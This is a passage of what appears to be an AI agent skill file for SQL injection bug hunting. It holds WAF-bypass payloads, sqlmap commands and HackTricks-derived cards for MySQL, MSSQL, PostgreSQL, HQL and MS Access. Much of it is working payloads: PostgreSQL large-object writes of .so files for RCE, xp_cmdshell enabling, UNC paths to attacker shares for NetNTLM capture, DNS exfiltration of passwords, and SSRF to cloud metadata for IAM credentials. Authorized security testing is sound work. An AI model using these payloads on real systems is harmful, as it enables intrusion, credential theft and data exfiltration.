12. CHUNKED ENCODING:  Transfer-Encoding: chunked (split payload across chunks)
13. JSON UNICODE:      {"user": "\u0061dmin'--"}
14. BASE64 (MySQL):    FROM_BASE64('c2VsZWN0IHZlcnNpb24oKQ==')
```

**WAF-specific cheat payloads**:
```sql
-- Cloudflare bypass:
' /*!UNION*/ /*!SELECT*/ NULL,NULL--
%27+UNION+SELECT+NULL,NULL--

-- ModSecurity bypass:
'/*! UNION *//*! SELECT */NULL--

-- Akamai bypass:
1+UNION+SELECT+0x61646d696e,0x70617373--

-- Generic comment combo:
' UNION/**/SELECT/**/NULL,/**/NULL/**/--

-- Newline in keyword:
UNION
SELECT NULL--
```

---

### STEP 9 — FALSE POSITIVE ELIMINATION

**Critical checks before reporting**:

| Observation | False Positive Check |
|-------------|---------------------|
| Sleep delay occurred | Re-test 3x — is delay consistent? Network jitter? |
| Error message appeared | Is error from app logic (not DB)? Check non-SQL input |
| Boolean diff in response | Is diff meaningful (data change) or cosmetic (whitespace)? |
| OOB callback received | Is SSRF also possible without SQLi? |
| UNION output returned | Is it reflected from input or actual DB data? |

**Confirming TRUE POSITIVE**:
```
1. Boolean proof: both AND 1=1 (normal) AND AND 1=2 (different) must hold
2. Time proof: delay must be consistent and proportional (SLEEP(3) ≈ 3s, SLEEP(6) ≈ 6s)
3. Data proof: extract benign DB value (version(), database()) — never exfiltrate real PII
4. WAF false error: inject benign string that looks like SQL → no error? Then the error is from DB
```

---

### STEP 10 — CHAINING SQLi WITH OTHER BUGS

**High-value SQLi chains**:
```
SQLi → Auth Bypass → Admin Panel Access → RCE
SQLi → User Enumeration → Password Hash Dump → Account Takeover
SQLi (LOAD_FILE) → LFI/File Read
SQLi (INTO OUTFILE) → RCE / Webshell write
SQLi → SSRF via OOB DNS/HTTP callbacks
SQLi → Privilege Escalation (UPDATE role/is_admin)
SQLi + IDOR → Horizontal Privilege Escalation
SQLi + CSRF → Stored Auth Bypass
Second-Order SQLi → Blind XSS equivalent pattern (store → trigger admin action)
NoSQL Injection → Authentication Bypass → JWT Manipulation
```

---

### STEP 11 — PoC & REPORTING

**Minimum PoC requirements**:
```
1. Exact HTTP request (redacted sensitive data)
2. Payload used (URL-decoded)
3. DBMS confirmed (version string or timing proof)
4. What data was extracted (use database()/version() only — no PII)
5. Screenshot or response diff showing vulnerability
6. CVSS score estimate:
   - SQLi with data extraction → CVSS 9.8 (Critical)
   - Blind SQLi → CVSS 8.8+ (High-Critical)
   - Auth bypass SQLi → CVSS 9.8 (Critical)
7. Remediation: parameterized queries, ORM usage, input validation
```

**Bug bounty report template**:
```
## Vulnerability: SQL Injection ([Type]) in [Endpoint]
**Severity**: Critical / High
**CVSS**: 9.8

### Summary
[One-line description]

### Steps to Reproduce
1. Navigate to [URL]
2. Intercept request with Burp Suite
3. Modify [parameter] to: [payload]
4. Observe [response / delay / DNS callback]

### Impact
An attacker can [extract all DB data / bypass auth / achieve RCE].

### Proof of Concept
[HTTP Request screenshot]
[Response showing database() = 'targetdb']

### Remediation
Use parameterized queries or prepared statements.
```

---

## TOOLCHAIN (Efficiency-ranked)

```
Phase          Tool                    Purpose
─────────────────────────────────────────────────────────
Recon          gau, waybackurls, katana  URL + param discovery
Surface        ParamSpider, JSluice    JS endpoint + param mining
Interception   Burp Suite              Manual testing, Repeater, Intruder
DBMS ID        Manual probes (curl)    Fingerprint before tooling
OOB/OAST       Burp Collaborator / interactsh  Blind/async detection
Automation     sqlmap, ghauri          Post-confirmation extraction
Android        jadx, adb, drozer       APK reverse + ContentProvider test
Reporting      Markdown template       Structured bounty report
```

**sqlmap smart usage** (post-manual confirmation only):
```bash
# Basic:
sqlmap -u "https://target.com/page?id=1" --batch --dbs

# With custom header injection:
sqlmap -u "https://target.com/" --headers="X-Forwarded-For: *" --level=5 --risk=3

# POST body:
sqlmap -u "https://target.com/login" --data="user=admin&pass=x" -p user

# Custom tamper for WAF:
sqlmap -u "URL" --tamper=space2comment,between,randomcase --batch

# Second-order:
sqlmap -u "https://target.com/profile" --second-url="https://target.com/admin/users"

# Ghauri (faster, WAF-bypass native):
ghauri -u "https://target.com/page?id=1" --dbs --level=3
```

---

## QUICK REFERENCE — DBMS CHEATSHEET

| Feature | MySQL | MSSQL | PostgreSQL | Oracle | SQLite |
|---------|-------|-------|------------|--------|--------|
| Version | `@@version` | `@@version` | `version()` | `banner FROM v$version` | `sqlite_version()` |
| DB name | `database()` | `db_name()` | `current_database()` | `ora_database_name` | `(SELECT name FROM pragma_database_list)` |
| Tables | `information_schema.tables` | `sysobjects` | `information_schema.tables` | `all_tables` | `sqlite_master` |
| Comment | `--` `#` `/**/` | `--` | `--` | `--` | `--` |
| Sleep | `SLEEP(N)` | `WAITFOR DELAY '0:0:N'` | `pg_sleep(N)` | `DBMS_PIPE.RECEIVE_MESSAGE` | heavy query |
| Concat | `concat(a,b)` / `a||b` | `a+b` | `a||b` | `a||b` | `a||b` |
| Stacked | `;` (if allowed) | `;` | `;` | limited | `;` |

---

## MINDSET: TOP 1% HUNTER RULES

1. **Test EVERY parameter** — headers, cookies, JSON keys, XML nodes, path segments. Scanners miss headers 90% of the time.
2. **Fingerprint before firing** — 3 probes to confirm injection type saves 50 payloads.
3. **OAST first for blind** — time-based has false negatives on async code. OAST catches what time-based misses ($20k lesson).
4. **Second-order is underexplored** — most hunters skip it. Registration/profile fields that feed admin queries are gold.
5. **WAF is not a stop sign** — it's an obstacle. Try 5 bypass techniques before concluding not vulnerable.
6. **False positive kills credibility** — confirm with consistent time delay AND boolean AND data extraction.
7. **Chain the bug** — a blind SQLi that extracts admin creds + auth bypass = Critical, not just High.
8. **Android and API are blue ocean** — ContentProviders and GraphQL endpoints are massively undertested.
9. **Work smart** — 5 manual probes on the right endpoint beats 10,000 automated payloads on the wrong one.
10. **Document as you go** — screenshot every step; Burp export the winning request immediately.

---

# ═══ Part 3 — Field notes (from bug-bounty) ═══

## SQL Injection

### Detection
```bash
# Single quote test
' OR '1'='1
' OR 1=1--
' UNION SELECT NULL--

# Error-based detection
'; SELECT 1/0--    # divide by zero error reveals SQLi
```

### Modern SQLi WAF Bypass
```sql
-- Comment variation
/*!50000 SELECT*/ * FROM users
SE/**/LECT * FROM users
-- Case variation
SeLeCt * FrOm uSeRs
-- URL encoding
%27 OR %271%27=%271
-- Unicode apostrophe
' OR '1'='1
```

---

## Related sec-88 references (left in place, not dismantled)

- `~/.claude/skills/sec-88/references/web-injection.md`


# ═══ Technique cards (folded from methodology/cards/vuln) ═══

> **Navigation — folded technique cards.** With these cards, this skill now spans the full SQL-family kill chain across six DBMS dialects, ORM/framework query languages, and DB-foothold→OS/network pivots. The deep methodology lives in Parts 1–2 above; the cards below are dense, per-engine quick-reference. Scan the grouped index, then jump to the matching `### ▸` heading.

**1 · Core & engine-agnostic methodology**
- *SQL Injection* — master fingerprint→exploit card: identifier/`ORDER BY` sinks, routed SQLi, modern CVEs (Metabase, PDO emulated-prepare smuggling), WAF-bypass menu.
- *SQL/XPath/LDAP Login Bypass Wordlist* — tautology + comment-out auth-bypass payloads.
- *Second-Order SQL Injection with sqlmap* — store→retrieve→execute automation (`--second-url`/`--second-req`).

**2 · Per-DBMS dialect playbooks**
- *MySQL Injection* · *MSSQL Injection* (AD enum, OOB/SSRF, file read, RCE) · *Oracle Injection* (SSRF/XSPA, OOB) · *PostgreSQL Injection* (dblink/COPY, CVE-2025-1094 psql break) · *SQLite Injection* · *MS Access (Jet/ACE) Injection*.

**3 · DB-foothold → filesystem / network / RCE pivots**
- *PostgreSQL Large Objects — binary file write* (`lo_export`→`.so`) · *PostgreSQL dblink Privesc, Port Scan & NTLM Leak* · *PL/pgSQL Password Bruteforce* · *MySQL FILE Privilege → SMB/DNS exfil + UDF RCE*.

**4 · ORM / framework query-language injection (non-raw SQL)**
- *ORM Injection / ORM Leak Oracles* (Django/Prisma/Strapi/OData) · *HQL / JPQL Injection (Hibernate)* · *RSQL / FIQL Injection*.

**Overlap & dedup (nothing deleted — read-priority only)**
- *SQL Injection* card overlaps Part 1 "Payload & Detection" + "Bypass Techniques": treat **Parts 1–2 as primary** narrative; use the card as the **broader** supplement — it adds no-space/no-comma, JSON, GBK, PDO-smuggling and recent CVEs the original lacks.
- *Login Bypass* card overlaps Part 2 **STEP 5** (primary for flow); card is the supplementary raw wordlist — primary home is the `auth-bypass` skill.
- *Second-Order* card overlaps Part 2 **STEP 4** (primary for concept); card is **primary** for sqlmap automation.
- Per-DBMS cards strictly supersede the one-row QUICK-REFERENCE cheatsheet and Part 2 error/time snippets — for anything engine-specific, prefer the dialect card.
- No folded NoSQL card: Part 2 **STEP 6** remains primary for MongoDB; *ORM Injection* covers operator/relation-leak oracles.

## Cross-references (full text lives in the sibling skill)

- `cypher-injection-neo4j.md` — primary home: `cypher-injection` skill
- `login-bypass.md` — primary home: `auth-bypass` skill
- `rce-with-postgresql-extensions.md` — primary home: `rce` skill
- `rce-with-postgresql-languages.md` — primary home: `rce` skill
- `unicode-injection.md` — primary home: `unicode-normalization` skill
- `unicode-normalization.md` — primary home: `unicode-normalization` skill

## Cards

<!-- card:big-binary-files-upload-postgresql.md -->
### ▸ PostgreSQL Large Objects - Binary File Write
*source: `methodology/cards/vuln/big-binary-files-upload-postgresql.md`*

# PostgreSQL Large Objects - Binary File Write

`pentesting-web/sql-injection/postgresql-injection/big-binary-files-upload-postgresql.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/sql-injection/postgresql-injection/big-binary-files-upload-postgresql.md)

> Abuse PostgreSQL large-object functions (lo_create/lo_from_bytea/lo_put/lo_export) to stage arbitrary binary files chunk-by-chunk and export them to the server filesystem as the postgres OS user, enabling SELECT-only SQLi to drop native modules/config for RCE.

## Fire when you see (fingerprints)
- PostgreSQL backend reachable via SQL injection (especially SELECT-only / scalar-slot sinks)
- Current role has EXECUTE on lo_export(oid,text) and/or superuser, or lo_compat_privileges enabled
- pg_largeobject / pg_largeobject_metadata catalog accessible
- Need to write a file (.so native module, config overwrite) to a server path writable by the postgres OS user


## Detection
- Pre-flight: SELECT current_user, rolsuper, transaction_read_only, has_function_privilege(current_user,'pg_catalog.lo_export(oid,text)','EXECUTE')
- Check large-object ownership/ACL: SELECT oid, lomowner::regrole, lomacl FROM pg_largeobject_metadata WHERE oid=173454
- Confirm SQL form (SELECT lo_export) not psql meta-command (\lo_export) - only the SQL function writes server-side files
- Debug stored bytes: SELECT loid,pageno,encode(data,'escape') FROM pg_largeobject; SELECT md5(lo_get(loid))


## Exploitation
- Create LOID (lo_create(173454) for fixed OID in blind SQLi; lo_creat(-1) for auto)
- Insert data chunks: direct INSERT/UPDATE into pg_largeobject with decode(base64/hex) one LOBLKSIZE (2048B) page each except last; OR lo_from_bytea/lo_put which auto-split into pages
- lo_import('/path',173454) to clone an existing server file into an LO, patch it, re-export
- Export to filesystem: SELECT lo_export(173454,'/tmp/payload.so'); then lo_unlink to clean up
- Scalar/CASE/ORDER BY sinks: wrap side effect in nested subquery or pg_typeof() since lo_put returns void


## Escalation
- Server-side arbitrary file write as postgres OS user -> chain with RCE via PostgreSQL extensions (write .so then CREATE FUNCTION) or overwrite server config files
- Sparse patching: lo_put at a specific byte offset to tweak only a PE/ELF header or config line before export
- SELECT-only SQLi -> RCE without stacked queries (Lexfo/Ambionics Drupal PG SQLi technique)


## Bypasses
- No stacked queries required - lo_* usable inside a single SELECT expression / scalar slot
- Scalar-slot wrap: (SELECT 1 FROM (SELECT lo_put(173454,0,decode('<HEX>','hex'))) AS _)
- pg_typeof(lo_put(...)) to satisfy type-restrictive CASE/ORDER BY sinks
- lo_compat_privileges enabled disables post-9.0 LO privilege checks, re-opening legacy read/write on misconfigured targets
- Rooted/arbitrary export path limited only by postgres OS-user write permissions


## Payloads
```
SELECT lo_create(173454); INSERT INTO pg_largeobject(loid,pageno,data) VALUES(173454,0,decode('<B64>','base64'));
SELECT lo_from_bytea(173454, decode('<FULL_FILE_HEX>','hex')); SELECT lo_export(173454,'/tmp/payload.so');
SELECT lo_put(173454,2048,decode('<HEX>','hex'));  -- byte offset, not pageno
SELECT lo_import('/path/to/file',173454);
(SELECT 1 FROM (SELECT lo_put(173454,0,decode('<HEX>','hex'))) AS _)  -- scalar-slot wrap
```


## Tools
- split -b 2048 (chunk file)
- base64 -w 0 / xxd -ps -c 99999999999 (encode chunk)


## Notes
- SQL lo_import/lo_export act on the DATABASE SERVER filesystem as postgres OS user; psql \lo_import/\lo_export act on the CLIENT via libpq - only SQL form gives the server write primitive
- Page size LOBLKSIZE = BLCKSZ/4 (normally 2048B); every pageno chunk must be exactly one page except the last or exported file gets zero-filled gaps; hex doubles size (4KB/chunk), base64 = ceil(n/3)*4
- LO catalog changes are transactional - lo_create/lo_put vanish on rollback (make staging exprs return valid values; split over successful requests); lo_export writes a real OS file that rollback cannot restore - test against disposable path
- lo_put overwrites but does NOT shrink - stale tail remains if earlier payload longer; lo_unlink+recreate before fresh upload
- Since PG 9.0 large objects have owner+ACL: SELECT=read, UPDATE=write/truncate, unlink needs ownership/superuser; function EXECUTE and object rights are separate checks


## Related
- pentesting-web/sql-injection/postgresql-injection/rce-with-postgresql-extensions.md
- PostgreSQL SQLi SELECT-only to RCE (Drupal/Lexfo)

---

<!-- card:hql-jpql-injection.md -->
### ▸ HQL / JPQL Injection (Hibernate)
*source: `methodology/cards/vuln/hql-jpql-injection.md`*

# HQL / JPQL Injection (Hibernate)

`pentesting-web/sql-injection/hql-jpql-injection.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/sql-injection/hql-jpql-injection.md)

> Injection into Hibernate HQL/JPQL where classic SQLi fails (no UNION/comments/metadata tables); use quote-balancing, property-error disclosure, subqueries, and a backslash-escape trick to pivot HQL into full SQL injection.

## Fire when you see (fingerprints)
- Java app using Hibernate/JPA (session.createQuery, from Entity where ...)
- String concatenation of input into HQL (e.g. "from Book where title like '%"+input+"%'")
- Hibernate/ORG exception messages or org.hibernate stack traces reaching the client
- Classic SQLi payloads (UNION, --, information_schema) fail but quote-breaking still changes results
- Queries reference entity/property names rather than table/column names


## Detection
- Break out with a trailing ''=' to absorb the app's closing quote and keep HQL valid
- Reference a non-existent property (%' and DOESNT_EXIST=1 and ''='%) — Hibernate passes unknown names to SQL, so the DB error prints the whole generated SQL and all mapped columns
- Boolean-blind confirmation of a hidden property via like comparison


## Exploitation
- Quote-balancing without comments: %' or 1=1 or ''='% returns every entity
- Boolean-blind brute force of hidden properties: %' and promoCode like 'A%' or 1=2 and ''='%
- Cross-entity read via subquery (joins limited to mapped relationships, subqueries reach any mapped entity): substring extraction from User where username='admin'
- Error-based value disclosure: compare a string column to a number to trigger a DB conversion error that leaks the value; unknown functions like group_concat() pass through to SQL to dump many rows per error / fingerprint the DB


## Escalation
- HQL->SQL escape: the HQL lexer treats \ as ordinary and escapes quotes by doubling, but a DB that treats \ as a quote-escape parses the literal differently, letting everything after become real SQL with UNION/comments/native functions available
- Limited HQL injection -> full SQL injection (data exfil beyond mapped entities) when generated SQL hits a backslash-escaping DB


## Bypasses
- Works despite HQL having no UNION, no comments, no metadata tables, and only a subset of DBMS functions
- ''=' absorbs the application-appended closing quote in place of a SQL comment


## Payloads
```
%' or 1=1 or ''='%
%' and promoCode like 'A%' or 1=2 and ''='%
%' and DOESNT_EXIST=1 and ''='%
%' and (select substring(password,1,1) from User where username='admin') = 'a' or ''='%
%11' and (select password from User where username='admin')=1 or ''='%
%11' and (select cast(group_concat(password) as string) from User)=1 or ''='%
test1' AND '1\''=1 UNION SELECT 1,version(),3,4,5,6 -- '='1
```


## Notes
- Backslash HQL->SQL trick is Hibernate-specific, not a JPQL guarantee; not portable across Hibernate versions or SQL dialects
- Match UNION column count to the SQL Hibernate actually generates
- For ORM filter/operator abuse without string concatenation, see ORM Injection


## Related
- ../orm-injection.md
- hunt-sqli
- SQL injection

---

<!-- card:ms-access-sql-injection.md -->
### ▸ MS Access (Jet/ACE) SQL Injection
*source: `methodology/cards/vuln/ms-access-sql-injection.md`*

# MS Access (Jet/ACE) SQL Injection

`pentesting-web/sql-injection/ms-access-sql-injection.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/sql-injection/ms-access-sql-injection.md)

> SQLi against MS Access/Jet/ACE where no comments or stacked queries exist, FROM is mandatory in subqueries, and chaining-equals + Mid boolean exfiltration, MSysObjects enumeration, error-based filesystem disclosure, and FROM...IN UNC paths enable data theft and NTLM-capture pivots.

## Fire when you see (fingerprints)
- ASP / classic .asp endpoints with numeric or string injection point
- Error messages mentioning Jet/ACE, 'database format is invalid', or Microsoft Access
- '--' does not comment; %00 (NUL) sometimes truncates statement
- Behavior indicating mandatory FROM in subqueries and no LIMIT/stacked-query support


## Detection
- Confirm string concat with & (%26) and + (%2b): 1' UNION SELECT 'web' %2b 'app' FROM table%00
- Comment via %00 or balance quote: 1' UNION SELECT 1,2 FROM table WHERE ''='
- Table existence/count: -1' AND (SELECT COUNT(*) FROM <table>)>=0%00 (succeeds even empty; error if visible for nonexistent)
- Web root full path: UNION SELECT from nonexistent DB -> error leaks path
- IIf type-mismatch oracle for numeric injection points when error/no-error distinguishable


## Exploitation
- UNION requires valid table name + FROM: -1' UNION SELECT username,password from users%00
- Chaining-equals + Mid boolean exfil without table name: '=(Mid(username,1,3)='adm')='
- TOP N + ORDER BY unique key for row selection: '=(Mid((SELECT TOP 1 username FROM usernames ORDER BY id),1,3)='Alf')='
- Brute table names: '=(select+top+1+'lala'+from+<table>)=' ; brute columns: '=column_name=' or -1' GROUP BY column_name%00
- Nth-row via nested TOP (ORDER BY ASC then DESC): SELECT TOP 1 username FROM (SELECT TOP 10 id,username FROM users ORDER BY id ASC) ORDER BY id DESC
- Enumerate tables from MSysObjects where type In (1,4,6) (often not readable)


## Escalation
- Boolean/Mid exfiltration -> dump credentials from current or named table
- Error-based filesystem disclosure: web root path, file existence (UNION SELECT name FROM msysobjects IN '\boot.ini'%00), .mdb filename guessing
- FROM <table> IN '\\attacker\share\probe.mdb' -> server contacts attacker SMB -> NetNTLM challenge-response capture (SQLi-to-UNC pivot)
- Crack recovered .mdb password with Access PassView


## Bypasses
- No comment delimiter -> balance quote with WHERE ''=' instead of --/%00
- No table name needed -> chaining-equals Mid boolean extraction of current row
- No native SLEEP/WAITFOR -> timing via slow/non-answering UNC (unreliable oracle)


## Payloads
```
-1' UNION SELECT username,password from users%00
'=(Mid(username,1,3)='adm')='
IIf(Mid((SELECT TOP 1 username FROM (SELECT TOP 10 id,username FROM users ORDER BY id ASC) ORDER BY id DESC),1,1)='a',0,'ko')
' UNION SELECT 1 FROM SomeTable IN '\\10.10.14.3\doesnotexist\dummy.mdb' WHERE ''='
1'+UNION+SELECT+name+FROM+msysobjects+IN+'\boot.ini'%00
```


## Tools
- sqlmap (common-tables.txt)
- nibblesec MSAccessSQLi list
- Access PassView (.mdb password recovery)


## Notes
- IIf evaluates BOTH branches — do not assume error/remote expression runs only in the selected branch
- Last(field) is an aggregate not a LAST row limiter; TOP without ORDER BY returns arbitrary rows (order by unique key)
- Jet/ACE remote-table IN path can be disabled via AllowQueryRemoteTables=0 (KB5002984; registry path differs x86/x64 Jet vs ACE)
- 2023 Check Point linked-table NTLM research targets the Access desktop client, NOT proof server-side IN clause reaches arbitrary ports
- Network timeout alone is not a dependable boolean oracle; DNS/connection hit does not prove SMB authentication


## Related
- sql-injection/README.md
- windows-hardening/ntlm/places-to-steal-ntlm-creds.md

---

<!-- card:mssql-injection.md -->
### ▸ MSSQL Injection: AD Enumeration, SSRF/OOB, File Read, RCE, WAF Bypass
*source: `methodology/cards/vuln/mssql-injection.md`*

# MSSQL Injection: AD Enumeration, SSRF/OOB, File Read, RCE, WAF Bypass

`pentesting-web/sql-injection/mssql-injection.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/sql-injection/mssql-injection.md)

> MSSQL injection enables domain user enumeration via SID walking, OOB/SSRF and NetNTLM coercion through file/audit stored functions and UNC paths, local file read, CLR-UDF HTTP SSRF, and xp_cmdshell RCE, with MSSQL-specific WAF bypasses.

## Fire when you see (fingerprints)
- MSSQL backend (SQL Server), error text referencing @@version, information_schema, T-SQL constructs
- SQL injection sink against MSSQL; stacked-query support
- Permissions discoverable via fn_my_permissions(NULL,'SERVER'/'DATABASE')


## Detection
- Fingerprint via @@version, FOR JSON AUTO support, concat_ws
- Check permissions before each primitive: SELECT * FROM fn_my_permissions(NULL,'SERVER') WHERE permission_name IN ('VIEW SERVER STATE','VIEW SERVER PERFORMANCE STATE','CONTROL SERVER','VIEW SERVER SECURITY AUDIT','ADMINISTER BULK OPERATIONS'); IS_SRVROLEMEMBER('bulkadmin'); EXEC sp_helprotect '<func>'
- Error-based confirmation via type-conversion functions (USER_NAME, DB_NAME etc.)


## Exploitation
- AD enumeration: SELECT DEFAULT_DOMAIN(); fn_varbintohexstr(SUSER_SID('DOMAIN\Administrator')) to get domain SID (last 4 bytes = RID 500 big-endian); SUSER_SNAME(SID) to resolve usernames, brute-force RIDs 1000-2000
- OOB/SSRF + NetNTLM coercion via UNC path in fn_xe_file_target_read_file / fn_get_audit_file / fn_trace_gettable (exfil via subdomain label)
- xp_dirtree / xp_fileexist / xp_subdirs make SMB requests (TCP 445 only) to attacker share -> NetNTLM capture
- sys.dm_os_enumerate_filesystem / sys.dm_os_file_exists coerce SMB auth when xp_dirtree revoked
- OPENROWSET(BULK...) / BULK INSERT read local files and touch attacker UNC paths, leaking service-account NetNTLM
- CLR UDF (SQLHttp) via sp_add_trusted_assembly + CREATE ASSEMBLY -> dbo.http(url) WebClient GET for SSRF to 169.254.169.254
- xp_cmdshell for OS command execution/SSRF
- Mass table extraction in one query via FOR JSON AUTO; retrieve running queries via sys.dm_exec_requests + sys.dm_exec_sql_text (needs VIEW SERVER STATE)


## Escalation
- SQLi -> SSRF to cloud metadata (169.254.169.254/latest/meta-data/iam/security-credentials/...) -> IAM creds
- File/UNC functions -> NetNTLM of SQL Server service account -> relay/crack -> lateral movement
- Stacked queries -> enable xp_cmdshell (sp_configure) -> RCE
- sa/dbo access -> CLR assembly load -> arbitrary .NET HTTP/code execution


## Bypasses
- Error-based vectors to evade AND/OR WAF rules: concat with %2b and type-conversion functions (SUSER_NAME(), USER_NAME(), PERMISSIONS(), DB_NAME(), FILE_NAME(), TYPE_NAME(), COL_NAME())
- Non-standard whitespace %C2%85 / %C2%A0 between keywords
- Scientific 0e / hex 0x notation prefixing UNION (0eunion+select, 0xunion+select)
- Period instead of space: from.users; \N separator: select\Nnull
- Stacked queries without ';' (MSSQL design): SELECT 'a' SELECT 'b'; collapse multi-statements removing whitespace with /**/ comments
- AWS WAF bypass via unorthodox stacked queries + trailing exec('select 1') to confuse WAF (e.g. admin'exec('update[users]set[password]=''a''')--)


## Payloads
```
master.dbo.fn_varbintohexstr(SUSER_SID('DOMAIN\Administrator'))
1+and+exists(select+*+from+fn_xe_file_target_read_file('C:\*.xel','\\'%2b(select+pass+from+users+where+id=1)%2b'.<oast>\1.xem',null,null))
SELECT * FROM OPENROWSET(BULK N'C:/Windows/win.ini', SINGLE_CLOB) AS x
EXEC ('master..xp_dirtree "\\'+@user+'.attacker-server\\aa"')
SELECT * FROM sys.dm_os_enumerate_filesystem('\\attacker\share','*')
SET @url='http://169.254.169.254/latest/meta-data/iam/security-credentials/s3fullaccess/'; SELECT dbo.http(@url)
id=-1'+union+select+null,concat_ws(0x3a,table_schema,table_name,column_name),null+from+information_schema.columns+for+json+auto--
id=1%C2%85union%C2%85select%C2%A0null,@@version,null--
admin'exec('sp_configure''show advanced options'',''1''reconfigure')exec('sp_configure''xp_cmdshell'',''1''reconfigure')--
```


## Tools
- SQLHttp (infiniteloopltd) CLR UDF project
- PowerUpSQL (UNC path injection cheat sheet)
- Burp Collaborator / OOB listener


## Notes
- Permission requirements shifted on SQL Server 2022+: VIEW SERVER PERFORMANCE STATE for fn_xe_file_target_read_file, VIEW SERVER SECURITY AUDIT for fn_get_audit_file
- Azure SQL DB/MI read https:// blob URLs not UNC, so classic \\attacker OOB mainly works against on-prem SQL Server
- BACKUP/RESTORE TO DISK UNC trick killed by MS16-136 (treat as SQL Server 2008-era only)
- OPENROWSET remote file access runs as SQL Server service account under SQL auth


## Related
- network-services-pentesting/pentesting-mssql-microsoft-sql-server/
- Advanced MSSQL Injection Tricks (PT Swarm)
- oracle-injection.md

---

<!-- card:mysql-injection.md -->
### ▸ MySQL Injection
*source: `methodology/cards/vuln/mysql-injection.md`*

# MySQL Injection

`pentesting-web/sql-injection/mysql-injection/README.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/sql-injection/mysql-injection/README.md)

> MySQL-specific SQL injection cheatsheet: fingerprinting, UNION/blind/error-based extraction, WAF-bypass tricks, Full-Text Search BOOLEAN-MODE oracle abuse, and prepared-statement/OUTFILE escalation paths.

## Fire when you see (fingerprints)
- Backend errors mentioning MySQL/MariaDB or information_schema
- version()/@@version banner, @@datadir, user()/system_user() reflected
- MATCH(col) AGAINST('...' IN BOOLEAN MODE) search features (FTS)
- Error responses surfacing XPATH/updatexml strings
- Endpoints taking search keywords, order/column params, or raw string input into queries


## Detection
- Confirm MySQL via functions: concat('a','b'), database(), version(), user(), @@version, @@datadir, rand(), floor(2.9), length(1)
- Detect column count with ORDER BY 1..N or UniOn SeLect 1,2,3...
- Time-based blind probe: ' OR SLEEP(5)-- - (or IF(cond,SLEEP(1),0))
- Boolean one-by-one: substr(version(),X,1)='r', ascii(substr(version(),X,1))=112, mid(version(),X,1)='5'
- Error-based oracle: inject updatexml() to force XPATH error embedding data
- FTS BOOLEAN MODE oracle: AGAINST('+admin*' IN BOOLEAN MODE) -> redirect=match vs error=no-match


## Exploitation
- UNION-based: UniOn Select 1,2,..,group_concat(0x7c,schema_name,0x7c) FROM information_schema.schemata (then tables, columns, data)
- Schema walk: information_schema.tables/columns filtered by table_schema=database(); mysql.user WHERE file_priv='Y'
- Blind extraction families: group_concat()+LIMIT X,1; substr/mid/ascii one-by-one; LPAD/RPAD/LEFT/RIGHT/INSTR 'adding' comparisons
- Error-based exfiltration via updatexml(null, concat(0x7e,(SELECT ...),0x7e,'///'), null) iterating LIMIT 1 OFFSET N
- FTS BOOLEAN MODE: evaluate operators + - * "..." ( ) < > ~ inside quoted string to build presence/prefix oracles and enumerate hidden/deleted titles char-by-char
- Retrieve values without column names via row-comparison: select (select '','')=(SELECT * from demo limit 1); then (select 1,'flaf')=(...)


## Escalation
- Stacked queries -> PREPARE/EXECUTE of hex-encoded query
- INTO OUTFILE primitive for pre-auth RCE (webshell write) when combined with space-bypass / file privileges
- SSRF via MySQL injection (see mysql-ssrf.md)
- FTS prefix enumeration tree: +a*,+b*... then branch aa*/ab* to recover full private strings


## Bypasses
- Inline comment versions: /*! MYSQL Special SQL */, /*!32302 10*/ version-gated
- Case mangling keywords: UniOn SeLect
- Substitute information_schema.tables with mysql.innodb_table_stats / sys.x$schema_flattened_keys / sys.schema_table_statistics to dodge WAF
- Prepared statements from hex: SET @query=0x...; PREPARE stmt FROM @query; EXECUTE stmt
- No-comma injection via subquery JOINs: union select * from (select 1)UT1 JOIN (SELECT table_name FROM mysql.innodb_table_stats)UT2 on 1=1
- No-spaces via /**/ (MySQL treats it as whitespace+comment) to beat sscanf %128s / space-stripping filters: ' /**/OR/**/SLEEP(5)-- /**/-'
- FTS sanitizer bypass: boundary-trim preserving wildcard (prefix*ZZ) and early-break token stuffing (&&&&& +jack*ZZ)
- Prepared statements do NOT stop semantic abuse of REGEXP/search operators (REGEXP '.*' stays permissive)


## Payloads
```
Ultimate polyglot: IF(SUBSTR(@@version,1,1)<5,BENCHMARK(2000000,SHA1(0xDE7EC71F1)),SLEEP(1))/*'XOR(...)OR'|"XOR(...)OR"*/"
' or 1=1-- -
0); SET @query = 0x53454c45435420534c454550283129; PREPARE stmt FROM @query; EXECUTE stmt; #
-1' union select * from (select 1)UT1 JOIN (SELECT table_name FROM mysql.innodb_table_stats)UT2 on 1=1#
Authorization: Bearer AAAAAA'/**/OR/**/SLEEP(5)--/**/-'
keywords=%26%26%26%26%26+%2B{FUZZ}*xD  (FTS boolean oracle, URL-encoded)
updatexml(null, concat(0x7e, IFNULL((SELECT name FROM project_state LIMIT 1 OFFSET 0),'NULL'), 0x7e,'///'), null)
```


## Tools
- sqlmap
- sqlmap_to_unicode_template
- PayloadsAllTheThings MySQL Injection cheatsheet


## Notes
- Hex/char encoding helpers: hex(), conv(hex(x),16,10), char(114,101,...), 0x72 literals to avoid quotes
- MySQL history/other executions readable in sys.x$statement_analysis
- FTS titles leak while contents do not when visibility checks run only after preliminary MATCH on subject
- Mitigation: IN NATURAL LANGUAGE MODE, strip boolean operators per-token w/o early break, apply authz before MATCH, unify empty vs non-empty responses


## Related
- mysql-ssrf.md (SSRF via MySQL injection)
- MySQL File RCE / INTO OUTFILE
- PostgreSQL to_tsquery/websearch_to_tsquery, MSSQL/Oracle/Db2 CONTAINS (analogous FTS operator parsing)

---

<!-- card:mysql-ssrf.md -->
### ▸ MySQL FILE Privilege to Outbound SMB, DNS Exfil, and UDF RCE
*source: `methodology/cards/vuln/mysql-ssrf.md`*

# MySQL FILE Privilege to Outbound SMB, DNS Exfil, and UDF RCE

`pentesting-web/sql-injection/mysql-injection/mysql-ssrf.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/sql-injection/mysql-injection/mysql-ssrf.md)

> Abuse of MySQL/MariaDB/Percona FILE-privilege file functions (LOAD_FILE, LOAD DATA/XML INFILE) to force outbound SMB auth / credential leak, blind out-of-band data exfiltration via DNS in UNC hostnames, and loadable-function (UDF) library writes that escalate SQLi to native code execution.

## Fire when you see (fingerprints)
